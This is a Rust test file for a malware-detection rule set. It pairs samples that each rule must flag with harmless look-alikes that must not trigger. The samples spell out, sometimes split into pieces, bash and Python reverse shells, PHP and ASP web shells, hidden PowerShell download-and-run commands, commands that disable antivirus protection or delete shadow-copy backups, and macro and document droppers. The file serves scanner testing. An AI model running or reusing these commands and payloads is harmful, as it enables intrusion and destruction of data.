//! Every built-in rule must find what it is made for, and stay silent on
//! something similar but harmless.
//!
//! No real malware here: only the few texts that the rules look for, cut in
//! pieces so that this file is not itself reported by an antivirus.

#![allow(clippy::unwrap_used)] // Helpers of a test file are tests too.

use std::collections::BTreeSet;
use std::time::Duration;

use malyx_core::Strength;
use malyx_rules::{Matcher, RuleSet, RuleSource};

/// The only rules allowed to call a file malicious.
const PROOFS: &[&str] = &[
    "malyx_eicar_test_file",
    "malyx_mirai",
    "malyx_notpetya",
    "malyx_wannacry",
];

fn windows_program(texts: &[&str]) -> Vec<u8> {
    [b"MZ\0\0", texts.join("\0").as_bytes()].concat()
}

fn linux_program(texts: &[&str]) -> Vec<u8> {
    [b"\x7fELF\0\0", texts.join("\0").as_bytes()].concat()
}

/// A Linux program whose texts are combined with `key`.
fn hiding(texts: &[&str], key: u8) -> Vec<u8> {
    let mut bytes = linux_program(&[]);
    bytes.extend(texts.join("\0").bytes().map(|byte| byte ^ key));
    bytes
}

fn utf16(text: &str) -> Vec<u8> {
    text.encode_utf16().flat_map(u16::to_le_bytes).collect()
}

/// A Windows shortcut reduced to its mandatory parts.
fn shortcut(target: &str, arguments: &str) -> Vec<u8> {
    let mut bytes = vec![0; 76];
    bytes[0] = 0x4C;
    bytes[4..20].copy_from_slice(&[1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46]);
    // It holds a relative path and arguments, both in UTF-16.
    bytes[20] = 0x08 | 0x20 | 0x80;
    for text in [target, arguments] {
        bytes.extend((text.len() as u16).to_le_bytes());
        bytes.extend(utf16(text));
    }
    bytes
}

/// A 64-bit Windows program that imports `functions` from the system.
fn importing(functions: &[&str], code: &[u8]) -> Vec<u8> {
    const RAW: usize = 0x400;
    const ADDRESS: usize = 0x1000;
    const LIBRARY: usize = 0x28;
    const TABLE: usize = LIBRARY + 16;

    let mut section = vec![0_u8; 0x400];
    section[LIBRARY..][..12].copy_from_slice(b"KERNEL32.dll");
    for (field, value) in [(0, TABLE), (12, LIBRARY), (16, TABLE)] {
        section[field..][..4].copy_from_slice(&((ADDRESS + value) as u32).to_le_bytes());
    }
    let mut name = TABLE + (functions.len() + 1) * 8;
    for (i, function) in functions.iter().enumerate() {
        section[TABLE + i * 8..][..8].copy_from_slice(&((ADDRESS + name) as u64).to_le_bytes());
        // Two bytes of index come first, and a zero ends the name.
        section[name + 2..][..function.len()].copy_from_slice(function.as_bytes());
        name += function.len() + 4;
    }
    section.extend(code);

    let mut bytes = vec![0_u8; RAW];
    bytes[..2].copy_from_slice(b"MZ");
    bytes[0x3C] = 0x80;
    bytes[0x80..0x84].copy_from_slice(b"PE\0\0");
    let mut put = |at: usize, size: usize, value: usize| {
        bytes[at..at + size].copy_from_slice(&value.to_le_bytes()[..size]);
    };
    let optional = 0x98;
    let header = optional + 0xF0;
    put(0x84, 2, 0x8664); // Processor
    put(0x86, 2, 1); // Number of sections
    put(0x94, 2, 0xF0); // Size of the optional header
    put(0x96, 2, 0x22); // Can be run
    put(optional, 2, 0x20B); // 64 bits
    put(optional + 32, 4, 0x1000); // Alignment in memory
    put(optional + 36, 4, 0x200); // Alignment in the file
    put(optional + 56, 4, 0x10_0000); // Size in memory
    put(optional + 60, 4, RAW); // Size of the headers
    put(optional + 68, 2, 3); // Console program
    put(optional + 108, 4, 16); // Number of directories
    put(optional + 120, 4, ADDRESS); // Imports
    put(optional + 124, 4, 40);
    put(header + 8, 4, section.len());
    put(header + 12, 4, ADDRESS);
    put(header + 16, 4, section.len());
    put(header + 20, 4, RAW);
    put(header + 36, 4, 0x6000_0020); // Code
    bytes[header..header + 5].copy_from_slice(b".text");
    bytes.extend(section);
    bytes
}

/// Bytes as irregular as encrypted code.
fn noise() -> Vec<u8> {
    let mut state = 1_u32;
    (0..20_000)
        .map(|_| {
            state = state.wrapping_mul(1_103_515_245).wrapping_add(12_345);
            (state >> 16) as u8
        })
        .collect()
}

/// `(rule that must match, content)`
/// Source of a macro, as it is once decompressed.
fn macro_source(lines: &[&str]) -> Vec<u8> {
    let start = "Attribute VB_Name = \"ThisDocument\"\r\n";
    [start, &lines.join("\r\n")].concat().into_bytes()
}

/// An object of the old Equation Editor of Word, with the name of a font.
fn equation(font: &[u8]) -> Vec<u8> {
    let mut bytes = vec![0; 28];
    bytes[..6].copy_from_slice(&[0x1C, 0, 0, 0, 2, 0]);
    bytes.extend([3, 1, 1, 3, 10, 10, 1, 8, 90, 90]);
    bytes.extend(font);
    bytes.extend([0; 40]);
    bytes
}

fn relation(kind: &str, target: &str) -> Vec<u8> {
    let schema = "http://schemas.openxmlformats.org";
    format!(
        "<Relationships xmlns=\"{schema}/package/2006/relationships\"><Relationship Id=\"rId1\" \
         Type=\"{schema}/officeDocument/2006/relationships/{kind}\" Target=\"{target}\" \
         TargetMode=\"External\"/></Relationships>"
    )
    .into_bytes()
}

fn suspicious() -> Vec<(&'static str, Vec<u8>)> {
    let encoded = "QQBB".repeat(12);
    let write = ["Write", "ProcessMemory"].concat();
    let injector = [write.as_str(), "VirtualAllocEx", "CreateRemoteThread"];
    let kill_switch = ["iuqerfsodp9ifjaposdfjhgosurij", "faewrwergwea.com"].concat();
    let (service, dropped) = (["msse", "csvc.exe"].concat(), ["tas", "ksche.exe"].concat());
    let wallet = ["1Mz7153HMuxXTuR2R1", "t78mGSdzaAtNbBWX"].concat();
    let mail = ["wowsmith", "123456@posteo.net"].concat();
    let author = ["gentil", "kiwi"].concat();
    let eicar = [
        r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-",
        "STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
    ]
    .concat();
    let php = ["<?php @ev", "al($_PO", "ST['x']); ?>"].concat();
    let asp = [
        "<%@ Page Language=\"Jscript\"%><%ev",
        "al(Request.Item[\"x\"]);%>",
    ]
    .concat();

    vec![
        ("malyx_eicar_test_file", eicar.into()),
        (
            "malyx_wannacry",
            windows_program(&[&kill_switch, &service, &dropped]),
        ),
        ("malyx_notpetya", windows_program(&[&wallet, &mail])),
        (
            "malyx_mirai",
            hiding(
                &["listening tun0", "LOLNOGTFO", "TSource Engine Query"],
                0x22,
            ),
        ),
        (
            "malyx_mirai",
            hiding(
                &["HTTPFLOOD", "REPORT %s:%s", "/bin/busybox kill -9 "],
                0x54,
            ),
        ),
        (
            "malyx_hidden_powershell",
            format!("powershell.exe -nop -w hidden -enc {encoded}").into(),
        ),
        (
            "malyx_hidden_powershell",
            utf16("PowerShell IEX (x).DownloadString('http://x.test') -WindowStyle Hidden"),
        ),
        (
            "malyx_script_dropper",
            "Set s = CreateObject(\"WScript.Shell\")\n\
             Set h = CreateObject(\"MSXML2.XMLHTTP\")\n\
             Set f = CreateObject(\"ADODB.Stream\")\n\
             f.SaveToFile p, 2\ns.Run p"
                .into(),
        ),
        (
            "malyx_packed_powershell",
            [
                "$b = [Convert]::FromBase64",
                "String($t)\n$s = New-Object IO.Compression.Gzip",
                "Stream($m, $d)\niex $r.ReadToEnd()",
            ]
            .concat()
            .into(),
        ),
        (
            "malyx_packed_powershell",
            utf16("$b = FromBase64String $t\n$c = $b | % { $_ -bxor 7 }\n[ScriptBlock]::Create($c)"),
        ),
        (
            "malyx_script_loads_a_program",
            [
                "[System.Reflection.Assembly]::Lo",
                "ad([Convert]::FromBase64",
                "String($t))",
            ]
            .concat()
            .into(),
        ),
        (
            "malyx_script_loads_a_program",
            [
                "$p = $k::Virtual",
                "Alloc(0, 9, 0x3000, 0x40)\n[Runtime.InteropServices.Marshal]::Copy($b, 0, $p, 9)\n",
                "$k::Create",
                "Thread(0, 0, $p, 0, 0, 0)",
            ]
            .concat()
            .into(),
        ),
        (
            "malyx_turns_off_protection",
            ["GetField('amsiInit", "Failed', 'NonPublic,Static').SetValue($null, $true)"]
                .concat()
                .into(),
        ),
        (
            "malyx_turns_off_protection",
            ["Set-Mp", "Preference -DisableRealtime", "Monitoring $true"].concat().into(),
        ),
        (
            "malyx_turns_off_protection",
            ["powershell -c \"Add-Mp", "Preference -Force -Exclusion", "Path 'C:\\'\""]
                .concat()
                .into(),
        ),
        (
            "malyx_turns_off_protection",
            [
                "[DllImport(\"kernel32\")] static extern bool Virtual",
                "Protect();\nGetProcAddress($m, \"AmsiScan",
                "Buffer\")",
            ]
            .concat()
            .into(),
        ),
        (
            "malyx_turns_off_protection",
            ["sc stop WinDe", "fend & echo done"].concat().into(),
        ),
        (
            "malyx_download_by_a_windows_tool",
            ["certutil.exe -url", "cache -split -f \"https://a.test/a.txt\" a.txt"].concat().into(),
        ),
        (
            "malyx_download_by_a_windows_tool",
            ["ms", "hta vbscript:Close(1)"].concat().into(),
        ),
        (
            "malyx_download_by_a_windows_tool",
            ["regsvr32 /s /n /u /i:", "https://a.test/a.sct scrobj.dll"].concat().into(),
        ),
        (
            "malyx_scrambled_script",
            [
                "var _0x1a2b=['a'];",
                &"_0x1a2b[0x0]+".repeat(60),
                "require(_0x1a2b[0x1]);",
            ]
            .concat()
            .into(),
        ),
        (
            "malyx_scrambled_script",
            "Set s = CreateObject(Decode(\"V1NjcmlwdA\"))".into(),
        ),
        (
            "malyx_scrambled_script",
            ["set k=abcdef\r\n", &"%k:~2,1%%k:~-3,1%".repeat(30)].concat().into(),
        ),
        (
            "malyx_scrambled_script",
            "cmd /c p^ow^er^sh^ell -File a.ps1".into(),
        ),
        (
            "malyx_deletes_backups",
            "vssadmin.exe delete shadows /all & bcdedit /set {default} recoveryenabled No".into(),
        ),
        (
            "malyx_reverse_shell",
            "#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n".into(),
        ),
        (
            "malyx_reverse_shell",
            "s.connect((\"192.0.2.1\",1));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);\
             subprocess.call([\"/bin/sh\",\"-i\"])"
                .into(),
        ),
        ("malyx_web_shell", php.into()),
        ("malyx_web_shell", asp.into()),
        (
            "malyx_ransom_note",
            "All your important files have been encrypted!\nTo decrypt them, pay 0.1 bitcoin."
                .into(),
        ),
        (
            "malyx_ransom_note",
            "Tous vos fichiers ont été chiffrés.\n\
             Pour les récupérer, le paiement se fait avec Tor Browser."
                .into(),
        ),
        ("malyx_hidden_code_injector", importing(&injector, &noise())),
        (
            "malyx_password_thief",
            windows_program(&[
                "SELECT origin_url, username_value, password_value FROM logins",
                "key4.db",
                "\\Telegram Desktop\\tdata",
            ]),
        ),
        (
            "malyx_cryptocurrency_miner",
            linux_program(&["stratum+tcp://pool.test:3333", "donate-level", "randomx"]),
        ),
        (
            "malyx_mimikatz",
            windows_program(&["sekurlsa", "lsadump", &author]),
        ),
        (
            "malyx_shortcut_runs_a_command",
            shortcut(
                r"..\Windows\System32\mshta.exe",
                "https://example.test/a.hta",
            ),
        ),
        (
            "malyx_macro_runs_a_program",
            macro_source(&[
                "Sub AutoOpen()",
                &["Set request = CreateObject(\"MSXML2.", "XMLHTTP\")"].concat(),
                &["CreateObject(\"WScript", ".Shell\").Run file"].concat(),
                "End Sub",
            ]),
        ),
        (
            "malyx_macro_hides_its_text",
            macro_source(&[
                "Private Sub Document_Open()",
                &["text = ", &"Chr(99) & ".repeat(80)].concat(),
                "CreateObject(text)",
            ]),
        ),
        (
            "malyx_excel_macro_runs_a_program",
            b"<xm:macrosheet><c r=\"A1\"><f>EXEC(\"calc\")</f></c></xm:macrosheet>".to_vec(),
        ),
        (
            "malyx_document_command_field",
            [
                &b"<w:instrText xml:space=\"preserve\"> DDE"[..],
                b"AUTO c:\\\\windows\\\\cmd.exe \"/k calc\" </w:instrText>",
            ]
            .concat(),
        ),
        (
            "malyx_document_loads_a_remote_program",
            relation("oleObject", &["https://a.example/a.ht", "ml!"].concat()),
        ),
        ("malyx_equation_exploit", equation(&[b'A'; 48])),
        (
            "malyx_pdf_runs_a_program",
            b"<< /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >>".to_vec(),
        ),
        (
            "malyx_shellcode_in_script",
            ["var code = une", "scape(\"", &"%u9090".repeat(30), "\");"]
                .concat()
                .into_bytes(),
        ),
    ]
}

/// `(what it is, content)`
fn harmless() -> Vec<(&'static str, Vec<u8>)> {
    let write = ["Write", "ProcessMemory"].concat();
    let injector = [write.as_str(), "VirtualAllocEx", "CreateRemoteThread"];
    let article = [
        "It asks for iuqerfsodp9ifjaposdfjhgosurij",
        "faewrwergwea.com, then runs tas",
        "ksche.exe and msse",
        "csvc.exe.",
    ]
    .concat();

    vec![
        (
            "regression 14: the word decrypt",
            "decrypt(key) restores a file encrypted with this wallet. Bitcoin.".into(),
        ),
        (
            "regression 14: help of a password manager",
            "Your data is encrypted. If you lose the key, nobody can recover it.".into(),
        ),
        (
            "regression 15: a program that reserves memory",
            importing(&["VirtualAlloc", "MapViewOfFile", "CreateThread"], &noise()),
        ),
        (
            "regression 15: a debugger, whose code is not hidden",
            importing(&injector, &[0x90; 20_000]),
        ),
        ("an article about WannaCry", article.into()),
        (
            "a tool that looks for Mirai",
            linux_program(&["listening tun0", "LOLNOGTFO", "TSource Engine Query"]),
        ),
        (
            "the installation command of Chocolatey",
            "powershell -NoProfile -ExecutionPolicy Bypass -Command \"iex ((New-Object \
             System.Net.WebClient).DownloadString('https://chocolatey.test/install.ps1'))\""
                .into(),
        ),
        (
            "PowerShell in a hidden window, with nothing else to hide",
            "powershell -WindowStyle Hidden -File backup.ps1".into(),
        ),
        (
            "a script that reads a certificate and compressed data",
            "$c = [Convert]::FromBase64String($text)\n\
             $s = New-Object IO.Compression.GzipStream($m, $d)\nWrite-Output $s"
                .into(),
        ),
        (
            "a script that loads a library from the disk",
            "[Reflection.Assembly]::LoadFrom(\"$PSScriptRoot\\a.dll\")\n\
             [Reflection.Assembly]::LoadWithPartialName('System.Drawing')"
                .into(),
        ),
        (
            "a script that sets the antivirus",
            "Set-MpPreference -DisableRealtimeMonitoring $false\n\
             Add-MpPreference -ExclusionPath 'C:\\projects\\build'\nsc query windefend"
                .into(),
        ),
        (
            "a script that loads a part of Windows by its name",
            [
                "Add-Type -AssemblyName System.IO.Compression.FileSystem\n",
                "[System.Reflection.Assembly]::Lo",
                "ad('WindowsBase,Version=4.0.0.0')",
            ]
            .concat()
            .into(),
        ),
        (
            "a library that lists the functions of Windows",
            ["!<arch>\n AmsiScan", "Buffer\0Virtual", "Protect\0VirtualProtectEx\0"]
                .concat()
                .into(),
        ),
        (
            "tools of Windows that download nothing",
            "certutil -hashfile a.iso SHA256\nregsvr32 /s a.dll\nmshta.exe C:\\a.hta\n\
             rundll32.exe shell32.dll,Control_RunDLL"
                .into(),
        ),
        (
            "a scrambled web page, that can start nothing",
            ["var _0x1a2b=['a'];", &"_0x1a2b[0x0]+".repeat(60), "document"].concat().into(),
        ),
        (
            "objects whose name is a variable, and a few letters of a variable",
            "Set s = CreateObject(name)\nSet t = CreateObject(str(dictionary))\nx = p^o^w\r\nset a=%b:~0,1%%b:~1,1%".into(),
        ),
        (
            "a script that starts a program",
            "Set s = CreateObject(\"WScript.Shell\")\ns.Run \"notepad.exe\"".into(),
        ),
        (
            "a single command about backups",
            "vssadmin list shadows\nvssadmin delete shadows /for=C:".into(),
        ),
        (
            "a network test",
            "bash -c 'echo > /dev/tcp/localhost/80' && echo open".into(),
        ),
        (
            "an ordinary web page",
            "<?php if (isset($_POST['name'])) { save($_POST['name']); } ?>".into(),
        ),
        (
            "a program that reads one browser",
            windows_program(&["SELECT origin_url, password_value FROM logins"]),
        ),
        (
            "the word list of a miner blocker",
            "stratum+tcp:// donate-level randomx xmrig".into(),
        ),
        (
            "the shortcut of a web application",
            shortcut(
                r"..\Program Files\Browser\browser.exe",
                "--app=https://example.test/",
            ),
        ),
        (
            "the shortcut of a command prompt",
            shortcut(r"..\Windows\System32\cmd.exe", "/k cd C:\\project"),
        ),
        (
            "a macro that starts by itself and calculates",
            macro_source(&[
                "Sub Workbook_Open()",
                "' The command shell and powershell are not used here.",
                "Range(\"A1\").Value = Chr(65) & \"b\"",
                "End Sub",
            ]),
        ),
        (
            "a macro that opens a program when a button is used",
            macro_source(&[
                "Sub OpenCalculator()",
                &["Shell", "(\"powershell -File report.ps1\")"].concat(),
                "End Sub",
            ]),
        ),
        (
            "an ordinary sheet",
            b"<worksheet><c r=\"A1\"><f>SUM(B1:B9)</f></c></worksheet>".to_vec(),
        ),
        (
            "a link to a cell of another document",
            b"<w:instrText> DDEAUTO Excel.Sheet.8 \"C:\\\\a.xls\" \"R1C1\" </w:instrText>".to_vec(),
        ),
        (
            "a template of the company",
            relation("attachedTemplate", "https://company.sharepoint.com/a.dotx"),
        ),
        ("an ordinary equation", equation(b"Times New Roman")),
        (
            "a PDF with a link and a form",
            b"<< /S /URI /URI (https://example.com) >> << /S /JavaScript /JS (AFNumber_Format(2);) >>"
                .to_vec(),
        ),
        (
            "a script that decodes a word",
            b"document.title = unescape(\"%u0061%u0062\");".to_vec(),
        ),
    ]
}

#[test]
fn every_rule_finds_what_it_is_made_for() {
    let rules = RuleSet::load(&RuleSource::Builtin).unwrap();
    let mut matcher = Matcher::new(&rules, Duration::from_secs(60));
    let mut tested = BTreeSet::new();
    for (rule, content) in suspicious() {
        let found = matcher.scan(&content).unwrap();
        let ids: Vec<&str> = found.iter().map(|e| e.id.as_str()).collect();
        assert_eq!(ids, [rule]);
        let is_proof = found[0].strength == Strength::Proof;
        assert_eq!(is_proof, PROOFS.contains(&rule), "{rule}");
        assert!(!found[0].summary.contains(rule), "{rule}: no description");
        tested.insert(rule);
    }
    assert_eq!(tested.len(), rules.len(), "a rule has no test: {tested:?}");
}

#[test]
fn harmless_files_are_not_accused() {
    let rules = RuleSet::load(&RuleSource::Builtin).unwrap();
    let mut matcher = Matcher::new(&rules, Duration::from_secs(60));
    for (what, content) in harmless() {
        assert_eq!(matcher.scan(&content).unwrap(), [], "{what}");
    }
}
